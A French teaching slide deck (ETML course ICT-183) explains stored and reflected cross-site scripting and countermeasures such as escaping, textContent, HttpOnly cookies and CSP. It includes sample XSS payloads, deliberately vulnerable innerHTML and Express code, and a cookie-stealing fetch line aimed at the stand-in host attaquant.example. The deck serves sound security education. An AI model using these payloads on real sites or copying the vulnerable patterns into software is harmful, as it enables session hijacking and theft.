---
theme: default
title: "Cross-Site Scripting (XSS)"
info: "Failles XSS stockées et réfléchies, vol de cookies, HttpOnly et contre-mesures"
author: ETML
transition: slide-left
mdc: true
---

# Cross-Site Scripting (XSS)

## Faire exécuter du code par le navigateur d'un autre

<div class="pt-12">
  <span class="px-2 py-1 rounded bg-blue-500 text-white">
    ICT-183 - Thématique 06
  </span>
</div>

---

# Les objectifs

À la fin de l'activité, vous serez capables de :

<v-clicks>

- **Expliquer** le principe de fonctionnement d'une faille XSS
- **Connaître** les bonnes pratiques à appliquer pour prévenir une attaque XSS

</v-clicks>

<!--
Faire reformuler aux élèves la définition de cet objectif.
-->

---

# Plan de la présentation

1. **Le principe** - faire exécuter son script par le navigateur d'un autre
2. **XSS stocké** - le script attend dans la base de données
3. **XSS réfléchi** - le script voyage dans un lien piégé
4. **Le butin** - `document.cookie` et l'attribut `HttpOnly`
5. **Les contre-mesures** - échapper, `textContent`, CSP
6. **Activité** - détecter et corriger deux sites vulnérables

---
layout: section
---

# Partie 1
## Le principe

---

# Définition de l'attaque

**XSS : Cross-Site Scripting**

L'attaquant utilise une plateforme web **vulnérable** pour y faire exécuter un code malicieux.

<v-click>

<div class="mt-4 p-3 bg-red-700 rounded text-red-100">

**Pour quoi faire ?** Faire exécuter (automatiquement ou non) un **script malveillant** à d'autres visiteurs.

</div>

</v-click>

<!--
Le XSS consiste à utiliser une plateforme web vulnérable pour introduire un script malveillant chez les internautes.
L'attaquant injecte son code dans le site légitime : le navigateur de la victime lui fait confiance et l'exécute à chaque visite.
-->

---

# Localiser une faille XSS

Pour trouver une faille XSS, on cherche à **observer et comprendre** ce qu'un utilisateur peut soumettre au serveur :

<v-clicks>

- Paramètres HTTP
- Champs de formulaire
- Cookies

</v-clicks>

<v-click>

Puis on regarde **comment ce contenu est ré-exposé** à l'utilisateur (le même ou un autre) par son client :

- Compréhension côté serveur
- Observation des réponses retournées

</v-click>

<!--
Le réflexe : suivre la donnée. D'où entre-t-elle ? Où ressort-elle dans une page ?
-->

---

# Deux scénarios principaux

La question à se poser : **où se trouve le script** avant d'arriver chez la victime ?

<div class="grid grid-cols-2 gap-6 mt-6">
<v-click>
<div class="p-3 bg-blue-800 rounded text-blue-100">

### Stocké (stored)

L'attaquant **dépose** son script sur le site (base de données, fichier).

Le site le sert ensuite à **tous les visiteurs** de la page.

</div>
</v-click>
<v-click>
<div class="p-3 bg-blue-800 rounded text-blue-100">

### Réfléchi (reflected)

L'attaquant **cache** son script dans un lien et pousse la victime à cliquer.

Le site le **renvoie aussitôt**, sans l'enregistrer.

</div>
</v-click>
</div>

<v-click>

<div class="mt-4 p-3 bg-orange-100 rounded text-orange-900">

Il existe aussi le XSS **DOM-based** : le JavaScript de la page place lui-même la donnée piégée dans le HTML, sans que le serveur intervienne.

</div>

</v-click>

<!--
Faire un schéma au tableau. Ce support détaille stored et reflected.
-->

---
layout: section
---

# Partie 2
## XSS stocké

---

# Stocké : brainstorm

<div class="mt-8 p-4 bg-blue-700 rounded text-blue-300 text-xl">

Sur quels sites un visiteur peut-il enregistrer un texte que **les autres** verront ?

</div>

<v-click>

<div class="mt-6">

Commentaires, livre d'or, forum, avis sur un produit, pseudo ou profil, messagerie, ticket de support, ...

</div>

</v-click>

---

# Stocké : le scénario du livre d'or

<v-clicks>

1. Un restaurant propose un **livre d'or** sur son site
2. L'attaquant poste un « commentaire » qui contient du JavaScript
3. Le serveur l'enregistre **tel quel** dans la base de données
4. Plus tard, la personne qui gère le site ouvre la page, **connectée en admin**
5. Son navigateur exécute le script : l'attaquant peut agir à sa place

</v-clicks>

<v-click>

<div class="mt-4 p-3 bg-red-700 rounded text-red-100">

**Aucun lien piégé nécessaire** : consulter la page habituelle suffit. Une seule injection touche tous les visiteurs.

</div>

</v-click>

---

# Stocké : le trajet du script

```mermaid {scale: 0.8}
sequenceDiagram
    actor A as Attaquant
    participant S as Serveur web
    participant D as Base de données
    actor V as Visiteurs
    A->>S: poste un commentaire piégé
    S->>D: enregistre tel quel
    V->>S: consulte le livre d'or
    S->>D: lit les commentaires
    S-->>V: renvoie le commentaire piégé
    Note over V: le navigateur exécute le script
```

<!--
C'est le stockage qui rend l'attaque persistante. La requête SQL peut être paramétrée (pas d'injection SQL) et la faille XSS exister quand même.
-->

---

# Stocké : où est la faille ?

La page affiche les commentaires avec `innerHTML` :

```js
commentsContainer.innerHTML += `<div>${comment.comText}</div>`
```

<v-click>

L'attaquant poste ce « commentaire » :

```html
<img src="x" onerror="alert('XSS')">
```

</v-click>

<v-clicks>

- L'image `x` n'existe pas : le chargement échoue
- L'erreur déclenche `onerror` : **le JavaScript s'exécute**
- Un `<script>` inséré via `innerHTML` ne s'exécute **pas** : filtrer `<script>` ne suffit donc pas

</v-clicks>

<v-click>

<div class="mt-2 p-2 bg-yellow-600 rounded text-yellow-200">

Le navigateur ne sait pas que ce code vient d'un visiteur : il l'exécute avec les droits **du site**.

</div>

</v-click>

---
layout: section
---

# Partie 3
## XSS réfléchi

---

# Réfléchi : brainstorm

<div class="mt-8 p-4 bg-blue-700 rounded text-blue-300 text-xl">

Quelle méthode connaissez-vous pour transmettre au serveur une donnée avec un lien ?

</div>

<v-click>

<div class="mt-6">

Les paramètres **GET** dans l'URL : `https://boutique.example/search?q=chaussures`

La page répond « Résultats pour **chaussures** » : le serveur **renvoie** ce qu'il a reçu, comme un miroir.

</div>

</v-click>

---

# Réfléchi : le scénario du faux e-mail

<v-clicks>

1. La victime reçoit un e-mail : « **Votre colis est bloqué**, cliquez ici »
2. Le lien pointe vers la **vraie** boutique, où la victime est connectée
3. Mais le paramètre de recherche contient un script

</v-clicks>

<v-click>

```text
https://boutique.example/search?q=<script>(vol de session)</script>
```

</v-click>

<v-clicks>

4. La boutique recopie `q` dans la page de résultats, sans l'échapper
5. Le navigateur exécute le script **avec les droits de la boutique**

</v-clicks>

<v-click>

<div class="mt-2 p-2 bg-red-700 rounded text-red-100">

Rien n'est enregistré sur le serveur : seule la personne **qui clique** est touchée. Le lien peut aussi arriver par SMS, chat, réseau social ou QR code.

</div>

</v-click>

<!--
Faire remarquer que le nom de domaine est correct et le certificat HTTPS valide : les réflexes anti-phishing habituels ne suffisent pas.
-->

---

# Réfléchi : le trajet du script

```mermaid {scale: 0.8}
sequenceDiagram
    actor A as Attaquant
    actor V as Victime
    participant S as Boutique (serveur)
    A->>V: envoie un lien piégé
    V->>S: clique : requête GET avec le script
    S-->>V: page de résultats contenant le script
    Note over V: le navigateur exécute le script
    V->>A: le script envoie des données
```

---

# Réfléchi : où est la faille ?

Côté serveur, la valeur reçue est collée directement dans le HTML :

```js
app.get('/search-results', (req, res) => {
  const searchTerm = req.query.q
  res.send(`<p>Search results for "${searchTerm}".</p>`)
})
```

<v-click>

<div class="mt-4 p-3 bg-yellow-600 rounded text-yellow-200">

`searchTerm` devrait être du **texte**. Ici, le navigateur le lit comme du **code HTML**.

</div>

</v-click>

---

# Devinette : que signifie `%3C` ?

<v-click>

Certains caractères sont écrits dans une URL avec `%` suivi de leur code en hexadécimal : c'est l'**encodage URL**.

| Caractère    | espace | `<`   | `>`   | `"`   | `/`   |
|--------------|--------|-------|-------|-------|-------|
| Dans l'URL   | `%20`  | `%3C` | `%3E` | `%22` | `%2F` |

</v-click>

<v-click>

Le lien piégé ressemble alors à ceci :

```text
https://boutique.example/search?q=%3Cscript%3Ealert(1)%3C%2Fscript%3E
```

</v-click>

<v-clicks>

- Pour l'attaquant : le script **voyage** dans le lien et devient **moins lisible**
- Le serveur **décode** : `req.query.q` vaut `<script>alert(1)</script>`

</v-clicks>

<v-click>

<div class="mt-2 p-2 bg-red-700 rounded text-red-100">

L'encodage URL sert au **transport**, ce n'est pas une protection.

</div>

</v-click>

---
layout: section
---

# Partie 4
## Le butin : les cookies

---

# `document.cookie` : pourquoi le voler ?

<v-clicks>

- Après la connexion, le serveur remet souvent un **cookie de session** (ou un JWT)
- Le navigateur le renvoie à chaque requête : c'est un **badge d'accès**
- En JavaScript, `document.cookie` lit les cookies de la page

</v-clicks>

<v-click>

Un script injecté peut les envoyer à l'attaquant :

```js
fetch('https://attaquant.example/?c=' + encodeURIComponent(document.cookie))
```

</v-click>

<v-click>

<div class="mt-4 p-3 bg-red-700 rounded text-red-100">

Avec ce cookie, l'attaquant se présente au site **à la place de la victime**, sans connaître son mot de passe.

</div>

</v-click>

<!--
Les sites de l'exercice ne posent pas de cookie de session. Démo : dans la console (F12), taper document.cookie = "session=abc123" puis exploiter la faille avec alert(document.cookie).
-->

---

# La parade : `HttpOnly`

Le serveur ajoute des attributs au moment de créer le cookie :

```js {all|2|3|4}
res.cookie('session', token, {
  httpOnly: true,     // hidden from JavaScript (document.cookie)
  secure: true,       // sent over HTTPS only
  sameSite: 'strict'  // not sent with cross-site requests
})
```

<v-click>

En-tête HTTP envoyé au navigateur :

```http
Set-Cookie: session=abc123; Path=/; HttpOnly; Secure; SameSite=Strict
```

</v-click>

<v-clicks>

- Le navigateur **envoie** toujours le cookie au serveur
- Le script ne peut plus le **lire**
- Vérifier : F12 > Application (ou Stockage) > Cookies, colonne `HttpOnly`

</v-clicks>

---

# `HttpOnly` ne corrige pas la faille

<div class="mt-4 p-3 bg-yellow-600 rounded text-yellow-200">

Le script injecté **s'exécute toujours**.

</div>

Il peut encore :

<v-clicks>

- Envoyer des requêtes au site au nom de la victime (le cookie part avec)
- Modifier la page, par exemple afficher un **faux formulaire de connexion**
- Lire ce qui est affiché ou saisi, ainsi que le `localStorage`

</v-clicks>

<v-click>

<div class="mt-4 p-3 bg-green-700 rounded text-green-200">

`HttpOnly` **limite les dégâts**. La correction consiste à empêcher l'injection.

</div>

</v-click>

---
layout: section
---

# Partie 5
## Les contre-mesures

---

# Contre-mesure 1 : échapper à l'affichage

**Échapper** : remplacer les caractères qui ont un sens en HTML par des **entités**, affichées comme du texte.

| Caractère | `&`     | `<`    | `>`    | `"`      | `'`     |
|-----------|---------|--------|--------|----------|---------|
| Entité    | `&amp;` | `&lt;` | `&gt;` | `&quot;` | `&#39;` |

<v-clicks>

- `<script>` devient `&lt;script&gt;` : **affiché**, jamais exécuté
- Avec npm : la librairie `escape-html` ; sinon, en vanilla JS :

</v-clicks>

<v-click>

```js
const escapeHtml = (s) => s
  .replaceAll('&', '&amp;')
  .replaceAll('<', '&lt;')
  .replaceAll('>', '&gt;')
  .replaceAll('"', '&quot;')
  .replaceAll("'", '&#39;')
```

</v-click>

<!--
L'ordre compte : & en premier. Ne pas confondre avec l'encodage URL (%3C), qui sert au transport.
-->

---

# Contre-mesure 2 : éviter `innerHTML`

<div class="p-3 bg-green-700 rounded text-green-200">

**Bonne pratique** : ne pas insérer une donnée non maîtrisée avec `element.innerHTML`.

</div>

À la place :

<v-clicks>

- Utiliser `textContent`
- Ou créer des éléments enfants et les ajouter (`append`)

</v-clicks>

<v-click>

```js {all|1|2|3-4}
// Unsafe: the content is parsed as HTML
el.innerHTML = userInput
// Safe: the content is treated as text
el.textContent = userInput
```

</v-click>

---

# Contre-mesure 3 : Content Security Policy

<div class="p-3 bg-green-700 rounded text-green-200">

**Bonne pratique** : mettre en place une **CSP** (Content Security Policy), en filet de sécurité.

</div>

En-tête HTTP, ou balise `meta` dans le HTML :

```html
<meta http-equiv="Content-Security-Policy" content="default-src 'self'">
```

<v-click>

<div class="mt-4 p-3 bg-blue-800 rounded text-blue-100">

`default-src 'self'` : le navigateur refuse les scripts venant d'ailleurs, ainsi que les scripts **inline** (`<script>...</script>`, `onerror="..."`).

</div>

</v-click>

---
layout: section
---

# Partie 6
## Activité

---

# Activité 1 : détecter et corriger deux sites vulnérables

<v-clicks>

- Document à remplir : [e-183-ALL-XSS.docx](https://etml-inf.github.io/183-SecuriteApplication/exercices/xss/e-183-ALL-XSS.docx) (à répondre directement dedans)
- Consignes, archives et services Docker : [page de la thématique XSS](https://etml-inf.github.io/183-SecuriteApplication/thematiques/06-xss)

</v-clicks>

<v-click>

<div class="mt-6 p-3 bg-yellow-600 rounded text-yellow-200">

Pour chaque site : **exploiter** la faille, **identifier** le type de XSS, puis **corriger** le code.

</div>

</v-click>

---
layout: center
class: text-center
---

# Conclusion

<v-click every=1>

Un XSS naît quand une donnée **non maîtrisée** est ré-affichée comme du **code**.

<div class="pt-12 mb-4">
  <span class="px-4 py-2 rounded bg-blue-500 text-white text-xl">
    Échapper, éviter innerHTML, ajouter HttpOnly et une CSP
  </span>
</div>

# Questions ?

</v-click>
